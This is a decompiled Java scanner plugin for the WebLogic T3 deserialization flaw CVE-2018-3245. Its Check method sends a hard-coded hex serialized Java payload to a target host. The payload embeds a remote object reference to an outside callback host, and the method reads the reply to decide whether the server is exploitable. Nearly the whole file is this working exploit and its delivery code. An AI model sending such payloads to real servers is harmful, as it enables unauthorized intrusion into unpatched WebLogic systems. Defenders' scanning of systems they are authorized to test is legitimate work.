/*
 * Decompiled with CFR 0.152.
 */
import com.artplugin.T3Protocol;
import java.net.URL;

public class CVE_2018_3245 {
    private String name = "weblogic T3\u53cd\u5e8f\u5217\u5316(CVE-2018-3245)";
    private String descript = "CVE-2018-2893 \u8865\u4e01\u7684\u7ed5\u8fc7\u3002";
    private String code = "CVE-2018-3245";

    public String Check(String string) throws Exception {
        String string2 = "ACED00057372002F636F6D2E73756E2E6A6E64692E726D692E72656769737472792E5265666572656E6365577261707065725F5374756200000000000000020200007872001A6A6176612E726D692E7365727665722E52656D6F746553747562E9FEDCC98BE1651A0200007872001C6A6176612E726D692E7365727665722E52656D6F74654F626A656374D361B4910C61331E03000078707739000A556E696361737452656600106430327A6D782E636579652E696F0000005000000000138EF9D200000000000000000000000000000078";
        String[] stringArray = new String[]{"weblogic.jms.common.StreamMessageImpl", "org.apache.commons.collections.functors.InvokerTransformer", "$Proxy", "weblogic.rjvm.ClassTableEntry", "weblogic"};
        URL uRL = new URL(string);
        String string3 = T3Protocol.sendPayload((String)uRL.getHost(), (int)uRL.getPort(), (String)string2, (int)3000);
        for (String string4 : stringArray) {
            if (!string3.contains(string4)) continue;
            return "\u5b58\u5728" + this.name;
        }
        return "\u672a\u53d1\u73b0" + this.name;
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.T3Verify.verify(target, callbackDomain, this.name, new String[]{"10.3.6.0", "12.1.3.0", "12.2.1.2", "12.2.1.3"});
    }

    public static void main(String[] stringArray) throws Exception {
        CVE_2018_3245 cVE_2018_3245 = new CVE_2018_3245();
        String string = cVE_2018_3245.Check("http://127.0.0.1:7001");
        System.out.println(string);
    }
}
